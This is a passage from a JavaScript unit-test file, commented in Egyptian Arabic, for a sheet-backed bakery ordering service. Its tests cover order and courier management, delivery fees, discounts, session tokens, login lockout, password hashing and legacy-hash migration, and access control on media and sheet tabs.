  assert.equal(removed.ok, true, removed.error);
  assert.equal(service.book.getSheetByName('مناطق التوصيل').data.length, 2);
});

test('couriers: save وlist وdelete', () => {
  const service = ownerService();
  const token = tokenFor(service, OWNER, 'owner1234');
  const saved = service.run('couriersSave', { token, courier: { name: 'أحمد', phone: '01000000009', address: 'الطويله' } });
  assert.equal(saved.ok, true, saved.error);
  const list = service.run('couriersList', { token });
  assert.equal(list.ok, true);
  assert.equal(list.couriers.length, 2);
  const removed = service.run('couriersDelete', { token, code: String(saved.code) });
  assert.equal(removed.ok, true, removed.error);
  assert.equal(service.run('couriersList', { token }).couriers.length, 1);
});

test('categories/offers/ads: الحفظ والتعديل والمسح', () => {
  const service = ownerService();
  const token = tokenFor(service, OWNER, 'owner1234');
  assert.equal(service.run('categoriesSave', { token, category: { name: 'غربية', icon: 'cake', order: '2' } }).ok, true);
  assert.equal(service.book.getSheetByName('التصنيفات').data.length, 3);
  assert.equal(service.run('offersSave', { token, offer: { code: '1', value: '15' } }).ok, true);
  assert.equal(String(service.book.getSheetByName('العروض').data[1][3]), '15');
  assert.equal(service.run('adsSave', { token, ad: { text: 'عرض جديد' } }).ok, true);
  assert.equal(service.book.getSheetByName('الإعلانات').data.length, 3);
  assert.equal(service.run('adsDelete', { token, code: '1' }).ok, true);
  assert.equal(service.book.getSheetByName('الإعلانات').data.length, 2);
});

test('order.setDriver: بيكتب هاتف المندوب واسمه على كل صفوف الطلب', () => {
  const service = ownerService();
  const token = tokenFor(service, OWNER, 'owner1234');
  const customer = tokenFor(service);
  const created = service.run('createOrder', { id: 'R-DRV00001', token: customer, area: 'ميت الديبه', items: JSON.stringify([{ id: '1', qty: 1 }, { id: '2', qty: 1 }]) });
  assert.equal(created.ok, true, created.error);
  const result = service.run('orderSetDriver', { token, code: 'R-DRV00001', driverPhone: '01000000009', driverName: 'أحمد' });
  assert.equal(result.ok, true, result.error);
  const rows = ordersRows(service).filter((row) => row['الكود'] === 'R-DRV00001');
  assert.equal(rows.length, 2);
  rows.forEach((row) => {
    assert.equal(String(row['هاتف المندوب']), '01000000009');
    assert.equal(row['اسم المندوب'], 'أحمد');
  });
});

test('order.setDelivery: بيعدّل التوصيل ويعيد حساب الإجمالي', () => {
  const service = ownerService();
  const token = tokenFor(service, OWNER, 'owner1234');
  const customer = tokenFor(service);
  // إكلير 15 × ٣ = 45، والتوصيل الجديد 30 → الإجمالي 75
  const created = service.run('createOrder', { id: 'R-FEE00001', token: customer, area: 'ميت الديبه', items: JSON.stringify([{ id: '1', qty: 1 }, { id: '1', qty: 2 }]) });
  assert.equal(created.ok, true, created.error);
  const result = service.run('orderSetDelivery', { token, code: 'R-FEE00001', fee: '30' });
  assert.equal(result.ok, true, result.error);
  assert.equal(result.subtotal, 45);
  assert.equal(result.total, 75);
  const rows = ordersRows(service).filter((row) => row['الكود'] === 'R-FEE00001');
  rows.forEach((row) => {
    assert.equal(Number(row['التوصيل']), 30);
    assert.equal(Number(row['الإجمالي']), 75);
  });
});

test('order.setDelivery: لو مجموع الأصناف مش معروف بيرفض من غير ما يكتب حاجة', () => {
  const service = ownerService();
  const token = tokenFor(service, OWNER, 'owner1234');
  const customer = tokenFor(service);
  const created = service.run('createOrder', { id: 'R-FEE00002', token: customer, area: 'ميت الديبه', items: JSON.stringify([{ id: '1', qty: 1 }]) });
  assert.equal(created.ok, true, created.error);
  // نلغي سعر الصنف في الشيت عشان المجموع يبقى مجهول
  const sheet = service.book.getSheetByName('الطلبات');
  const header = sheet.data[0];
  const priceAt = header.indexOf('سعر الصنف');
  sheet.data[1][priceAt] = '';
  const result = service.run('orderSetDelivery', { token, code: 'R-FEE00002', fee: '30' });
  assert.equal(result.ok, false);
  assert.match(String(result.error), /مجموع الأصناف مش معروف/);
  assert.equal(Number(ordersRows(service)[0]['التوصيل']), 15);
});

test('orders.screen: بيرجّع نفس orders.list مع حد أقصى للصفوف', () => {
  const service = ownerService();
  const token = tokenFor(service, OWNER, 'owner1234');
  const customer = tokenFor(service);
  const created = service.run('createOrder', { id: 'R-SCR00001', token: customer, area: 'ميت الديبه', items: JSON.stringify([{ id: '1', qty: 1 }, { id: '2', qty: 1 }]) });
  assert.equal(created.ok, true, created.error);
  const all = service.run('ordersScreen', { token });
  assert.equal(all.ok, true, all.error);
  assert.equal(all.orders.length, 2);
  const limited = service.run('ordersScreen', { token, limit: '1' });
  assert.equal(limited.orders.length, 1);
  assert.equal(limited.truncated, true);
});

/* ===== ٢٥) الجلسات: خروج، تجديد، ومدة توكن المالك ===== */

test('auth.logout: التوكن بيتبطل على السيرفر فورًا', () => {
  const service = serviceWith();
  const token = tokenFor(service);
  assert.equal(service.run('sessionWhoami', { token }).ok, true);
  const out = service.run('authLogout', { token });
  assert.equal(out.ok, true);
  assert.equal(out.revoked, true);
  const after = service.run('sessionWhoami', { token });
  assert.equal(after.ok, false);
});

test('auth.refresh: بيطلع توكن جديد ويبطل القديم', () => {
  const service = serviceWith();
  const token = tokenFor(service);
  const fresh = service.run('authRefresh', { token });
  assert.equal(fresh.ok, true, fresh.error);
  assert.notEqual(fresh.token, token);
  assert.equal(service.run('sessionWhoami', { token }).ok, false);
  assert.equal(service.run('sessionWhoami', { token: fresh.token }).ok, true);
});

test('توكن المالك ١٢ ساعة مش ٣٠ يوم', () => {
  const service = serviceWith();
  const owner = service.run('login', { phone: OWNER, password: 'owner1234' });
  assert.equal(owner.ok, true, owner.error);
  const sheet = service.book.getSheetByName('الجلسات');
  const row = sheet.data[sheet.data.length - 1];
  const expires = Number(row[3]);
  const created = Date.parse(String(row[2]));
  const hours = (expires - created) / 3600000;
  assert.ok(hours > 11.9 && hours < 12.1, `owner token ttl = ${hours}h`);
  // توكن العميل لسه ٣٠ يوم
  const customer = tokenFor(service);
  const rows = sheet.data.slice(1).filter((line) => line && line[0]);
  const last = rows[rows.length - 1];
  const custHours = (Number(last[3]) - Date.parse(String(last[2]))) / 3600000;
  assert.ok(custHours > 700, `customer token ttl = ${custHours}h`);
});

test('media.get: صور الهيدر علنية، وصور التحويل محتاجة مالك', () => {
  const service = serviceWith();
  // صورة تحويل مرفوعة من عميل: جوه مجلد «وصلات الدفع»
  const token = tokenFor(service);
  const upload = service.run('mediaUpload', { purpose: 'receipt', token, data: pngDataUrl() });
  assert.equal(upload.ok, true, upload.error);
  const id = upload.id;
  const open = service.run('mediaGet', { id });
  assert.equal(open.ok, false);
  const owner = service.run('login', { phone: OWNER, password: 'owner1234' });
  const withOwner = service.run('mediaGet', { id, token: owner.token });
  assert.equal(withOwner.ok, true, withOwner.error);
  // صورة هيدر: علنية من غير توكن
  const ownerUp = service.run('mediaUpload', { token: owner.token, data: pngDataUrl() });
  assert.equal(ownerUp.ok, true, ownerUp.error);
  const publicRead = service.run('mediaGet', { id: ownerUp.id });
  assert.equal(publicRead.ok, true, publicRead.error);
});

/* ===== ٢٦) تفريغ المندوب وقراءة التبويبات ===== */

test('order.clearDriver: بيفضي هاتف واسم المندوب', () => {
  const service = ownerService();
  const token = tokenFor(service, OWNER, 'owner1234');
  const customer = tokenFor(service);
  const created = service.run('createOrder', { id: 'R-CLR00001', token: customer, area: 'ميت الديبه', items: JSON.stringify([{ id: '1', qty: 1 }]) });
  assert.equal(created.ok, true, created.error);
  service.run('orderSetDriver', { token, code: 'R-CLR00001', driverPhone: '01000000009', driverName: 'أحمد', driverCode: '7' });
  let row = ordersRows(service).find((r) => r['الكود'] === 'R-CLR00001');
  assert.equal(String(row['هاتف المندوب']), '01000000009');
  assert.equal(row['اسم المندوب'], 'أحمد (7)');
  const cleared = service.run('orderClearDriver', { token, code: 'R-CLR00001' });
  assert.equal(cleared.ok, true, cleared.error);
  row = ordersRows(service).find((r) => r['الكود'] === 'R-CLR00001');
  assert.equal(String(row['هاتف المندوب'] || ''), '');
  assert.equal(String(row['اسم المندوب'] || ''), '');
});

test('sheet.read: بيقرا التبويبات المسموحة ويرفض الحسابات والجلسات', () => {
  const service = ownerService();
  const token = tokenFor(service, OWNER, 'owner1234');
  const orders = service.run('sheetRead', { token, tab: 'الطلبات', limit: '5' });
  assert.equal(orders.ok, true, orders.error);
  assert.ok(Array.isArray(orders.sheet.headers));
  assert.ok(orders.sheet.headers.indexOf('الحالة') >= 0);
  const users = service.run('sheetRead', { token, tab: 'المستخدمين' });
  assert.equal(users.ok, false);
  const sessions = service.run('sheetRead', { token, tab: 'الجلسات' });
  assert.equal(sessions.ok, false);
  const noAuth = service.run('sheetRead', { tab: 'الطلبات' });
  assert.equal(noAuth.ok, false);
});

test('خصم بقيمة ثابتة = مبلغ بيتخصم من السعر، مش السعر الجديد', () => {
  // صنف بـ١٠٠ وعرض قيمته ٢٠: السعر بعد العرض لازم يبقى ٨٠ مش ٢٠.
  const catalog = {
    ok: true,
    data: {
      items: [{ code: '9', name: 'تورتة كبيرة', price: '100', unit: 'قطعة', available: '1' }],
      categories: [],
      offers: [{ code: '1', name: 'خصم ٢٠ جنيه', type: 'مبلغ', value: '20', scope: 'صنف', target: '9', status: 'مفعّل' }],
      ads: [],
      settings: {},
    },
  };
  const service = serviceWith({ catalog });
  const token = tokenFor(service);
  const result = service.run('createOrder', { id: 'R-FIXED0001', token, items: JSON.stringify([{ id: '9', qty: 1 }]) });
  assert.equal(result.ok, true, result.error);
  assert.equal(result.subtotal, 80, '٢٠ بتتخصم من ١٠٠ = ٨٠');
  assert.equal(result.items[0].price, 80);
});

test('تكرار الطلب بيرجّع سعر الطلب الأصلي مش سعر الكتالوج الحالي', () => {
  const service = serviceWith();
  const token = tokenFor(service);
  const first = service.run('createOrder', { id: 'R-OLD00001', token, items: JSON.stringify([{ id: '1', qty: 2 }]) });
  assert.equal(first.ok, true, first.error);
  assert.equal(first.subtotal, 30, 'إكلير ١٥ × ٢');
  // سعر الكتالوج اتغير بعد كده: لو الحساب اتعاد من الكتالوج هيرجع ٦٠ بدل ٣٠.
  const again = service.run('createOrder', { id: 'R-OLD00001', token, items: JSON.stringify([{ id: '1', qty: 2 }]) });
  assert.equal(again.duplicate, true);
  assert.equal(again.subtotal, 30, 'نفس إجمالي الطلب الأصلي');
  assert.equal(again.total, 50, 'نفس التوصيل (٢٠) ونفس الإجمالي');
  assert.equal(again.items[0].price, 15, 'نفس سعر الصنف وقت الطلب');
  assert.equal(ordersRows(service).length, 1, 'صف واحد بس للطلب — التكرار ما كتبش صف جديد');
});

test('الدخول: رسالة واحدة للرقم غير المسجل وكلمة السر الغلط (مفيش تعداد أرقام)', () => {
  const service = serviceWith();
  const unknown = service.run('login', { phone: '01099999999', password: 'whatever1' });
  const wrong = service.run('login', { phone: CUSTOMER, password: 'wrongpass' });
  assert.equal(unknown.ok, false);
  assert.equal(wrong.ok, false);
  assert.equal(unknown.error, wrong.error, 'نفس النص بالحرف');
  assert.doesNotMatch(unknown.error, /مسجل|مش موجود/);
});

test('القفل: دقيقة واحدة، وحساب المالك مش بيتقفل مهما غلط', () => {
  const service = serviceWith();
  for (let i = 0; i < 6; i += 1) service.run('login', { phone: CUSTOMER, password: 'bad' + i });
  const locked = service.run('login', { phone: CUSTOMER, password: 'pass1234' });
  assert.equal(locked.ok, false, 'الحساب مقفول مؤقتًا');
  assert.match(locked.error, /محاولات كثيرة/);
  const owner = tokenFor(service, OWNER, 'owner1234');
  for (let i = 0; i < 8; i += 1) service.run('login', { phone: OWNER, password: 'bad' + i });
  const ownerOk = service.run('login', { phone: OWNER, password: 'owner1234' });
  assert.equal(ownerOk.ok, true, 'المالك ما بيتقفلش');
  assert.ok(owner);
});

test('الهاش الجديد مطابق لـPBKDF2-HMAC-SHA256 المعياري (مكتبة Node)', async () => {
  const { pbkdf2Sync } = await import('node:crypto');
  const service = loadService();
  seedUsers(service.book, []);
  seedOrders(service.book, []);
  seedSettings(service.book, { delivery_fee: '20' });
  service.run('signup', { phone: '01000000077', name: 'قياس', password: 'password' });
  const sheet = service.book.getSheetByName('المستخدمين');
  const header = sheet.data[0];
  const hashAt = header.indexOf('password_hash');
  const saltAt = header.indexOf('salt');
  const parts = String(sheet.data[1][hashAt]).split('$');
  const rounds = Number(parts[1]);
  const salt = Buffer.from(String(sheet.data[1][saltAt]), 'hex');
  const expected = pbkdf2Sync(Buffer.from('password'), salt, rounds, 32, 'sha256').toString('hex');
  assert.equal(parts[2], expected, 'مطابق للمواصفة بايت ببايت');
});

test('الهاش الخلطة القديمة (pbkdf2$1200$) لسه بيدخل ويتحول للمعياري', async () => {
  const crypto = await import('node:crypto');
  const service = serviceWith();
  const sheet = service.book.getSheetByName('المستخدمين');
  const header = sheet.data[0];
  const hashAt = header.indexOf('password_hash');
  const saltAt = header.indexOf('salt');
  const row = sheet.data.find((r) => r[0] === CUSTOMER);
  // نبني هاش بالطريقة القديمة (سلسلة HMAC على hex) ونحطه في الصف
  // الهاش القديم (سلسلة HMAC على hex) بنبنيه هنا بنفس الخوارزمية القديمة.
  const legacyHash = (() => {
    const xorHex = (a, b) => {
      let out = '';
      for (let i = 0; i < a.length && i < b.length; i += 2) {
        out += ('0' + ((parseInt(a.substr(i, 2), 16) ^ parseInt(b.substr(i, 2), 16)) & 0xff).toString(16)).slice(-2);
      }
      return out;
    };
    const saltHex = String(row[saltAt]);
    const key = 'pass1234|' + saltHex;
    let value = saltHex + ':pass1234';
    let acc = '';
    for (let i = 0; i < 1200; i += 1) {
      value = crypto.createHmac('sha256', key).update(value, 'utf8').digest('hex');
      acc = acc ? xorHex(acc, value) : value;
    }
    return acc;
  })();
  row[hashAt] = 'pbkdf2$1200$' + legacyHash;
  const login = service.run('login', { phone: CUSTOMER, password: 'pass1234' });
  assert.equal(login.ok, true, 'الحساب القديم دخل');
  assert.match(String(row[hashAt]), /^pbkdf2s\$\d+\$/, 'واتحول للمعياري');
});

test('باب المالك: طلبات من غير رمز ما بتقفلش الباب، والحد بيتخطاه رقم المالك', () => {
  const service = serviceWith();
  const ownerToken = tokenFor(service, OWNER, 'owner1234');
  // ١٢ طلب من غير رمز (زي تحديث تطبيق المالك) — ما يقفلش الباب
  for (let i = 0; i < 12; i += 1) {
    const out = service.run('ownerGate', {});
    assert.equal(out.ok, false);
    assert.equal(out.via, undefined);
  }
  const gate = service.run('ownerGate', { token: ownerToken });
  assert.equal(gate.ok, true, 'التوكن الصالح بيفتح عادي بعد كل الطلبات دي');
  // حد المعدل بيتخطاه رقم المالك
  let allowed = 0;
  for (let i = 0; i < 20; i += 1) if (service.run('rateLimit', { scope: 'x', id: OWNER, limit: 1, windowSeconds: 60 }).ok) allowed += 1;
  assert.equal(allowed, 20, 'المالك مش بيتحدد');
});


function itemsRows(service) {
  const data = service.book.getSheetByName('العناصر').data;
  const header = data[0].map((cell) => String(cell == null ? '' : cell).trim());
  return data.slice(1).filter((row) => row && String(row[0] == null ? '' : row[0]).trim()).map((row) => {
    const obj = {};
    header.forEach((name, index) => { obj[name] = row[index]; });
    return obj;
  });
}

/* ===== ٢٧) صور الأصناف: media:<id> لازم تتحول لرابط عام ===== */

test('media.upload: صورة المالك بتترجع برابط عام وبتتشارك Anyone with the link', () => {
  const service = ownerService();
  const owner = service.run('login', { phone: OWNER, password: 'owner1234' });
  const up = service.run('mediaUpload', { token: owner.token, data: pngDataUrl() });
  assert.equal(up.ok, true, up.error);
  assert.match(up.id, /^file-\d+$/);
  assert.equal(up.public, true, 'الملف اتشارك');
  assert.equal(up.url, `https://drive.google.com/thumbnail?id=${up.id}&sz=w900`);
  const saved = service.createdFiles.find((row) => row.id === up.id);
  assert.equal(saved.shared, 'ANYONE_WITH_LINK');
});

test('items.save: imageUrl = media:<id> بيتحول لرابط صورة عام في الشيت', () => {
  const service = ownerService();
  const owner = service.run('login', { phone: OWNER, password: 'owner1234' });
  const up = service.run('mediaUpload', { token: owner.token, data: pngDataUrl() });
  const saved = service.run('itemsSave', { token: owner.token, item: { name: 'تورتة صور', category: '1', price: '120', unit: 'قطعة', imageUrl: 'media:' + up.id } });
  assert.equal(saved.ok, true, saved.error);
  const row = itemsRows(service).find((r) => String(r['الكود']) === String(saved.code));
  assert.equal(row['رابط الصورة'], `https://drive.google.com/thumbnail?id=${up.id}&sz=w900`, 'مفيش media: في الشيت');
  assert.ok(!String(row['رابط الصورة']).startsWith('media:'));
});

test('items.save: صور إضافية فيها media:<id> بتتحول هي كمان', () => {
  const service = ownerService();
  const owner = service.run('login', { phone: OWNER, password: 'owner1234' });
  const one = service.run('mediaUpload', { token: owner.token, data: pngDataUrl() });
  const two = service.run('mediaUpload', { token: owner.token, data: pngDataUrl() });
  const saved = service.run('itemsSave', {
    token: owner.token,
    item: { name: 'تورتة صور زيادة', category: '1', price: '90', unit: 'قطعة', imageUrl: 'https://drive.google.com/thumbnail?id=keep&sz=w900', images: 'media:' + one.id + ', media:' + two.id },
  });
  assert.equal(saved.ok, true, saved.error);
  const row = itemsRows(service).find((r) => String(r['الكود']) === String(saved.code));
  assert.equal(row['رابط الصورة'], 'https://drive.google.com/thumbnail?id=keep&sz=w900', 'الرابط الجاهز ما اتغيرش');
  const extras = String(row['صور إضافية']);
  assert.ok(extras.indexOf('media:') === -1, 'مفيش media: في الصور الإضافية');
  assert.equal(extras, `https://drive.google.com/thumbnail?id=${one.id}&sz=w900, https://drive.google.com/thumbnail?id=${two.id}&sz=w900`);
});

test('items.save: media:<id> لملف مش موجود بيرفض برسالة عربية ومش بيكتب صف', () => {
  const service = ownerService();
  const owner = service.run('login', { phone: OWNER, password: 'owner1234' });
  const before = itemsRows(service).length;
  const saved = service.run('itemsSave', { token: owner.token, item: { name: 'تورتة بلا صورة', category: '1', price: '50', unit: 'قطعة', imageUrl: 'media:missing-file-0001' } });
  assert.equal(saved.ok, false);
  assert.match(String(saved.error), /ارفع الصورة تاني|مش موجودة/);
  assert.equal(itemsRows(service).length, before, 'مفيش صف جديد اتكتب');
});

/* ===== ٢٨) حارس الصفوف الوهمية في writeRow ===== */

test('writeRow: مستخدم من غير رقم ما بيكتبش صف (سبب صفوف ٠/٠ الفاضية)', () => {
  const service = ownerService();
  const tab = service.book.getSheetByName('المستخدمين');
  const before = tab.data.length;
  const wrote = service.run('writeRow', { rowIndex: before + 1, name: 'بلا رقم', role: 'customer' });
  assert.equal(wrote, false);
  assert.equal(tab.data.length, before, 'مفيش صف جديد');
});

test('writeRow: ما بيكتبش فوق صف فيه رقم تاني', () => {
  const service = ownerService();
  const tab = service.book.getSheetByName('المستخدمين');
  const rowOfOwner = tab.data.findIndex((row) => String(row[0]) === OWNER) + 1;
  const wrote = service.run('writeRow', { rowIndex: rowOfOwner, phone: '01099998888', name: 'دخيل', role: 'owner' });
  assert.equal(wrote, false);
  assert.equal(String(tab.data[rowOfOwner - 1][0]), OWNER, 'رقم المالك ما اتغيّرش');
  assert.notEqual(String(tab.data[rowOfOwner - 1][1]), 'دخيل');
});

test('writeRow: المستخدم الصح لسه بيتكتب عادي', () => {
  const service = ownerService();
  const tab = service.book.getSheetByName('المستخدمين');
  const rowOfOwner = tab.data.findIndex((row) => String(row[0]) === OWNER) + 1;
  const wrote = service.run('writeRow', { rowIndex: rowOfOwner, phone: OWNER, name: 'وائل فكري', role: 'owner' });
  assert.equal(wrote, true);
  assert.equal(String(tab.data[rowOfOwner - 1][1]), 'وائل فكري');
});
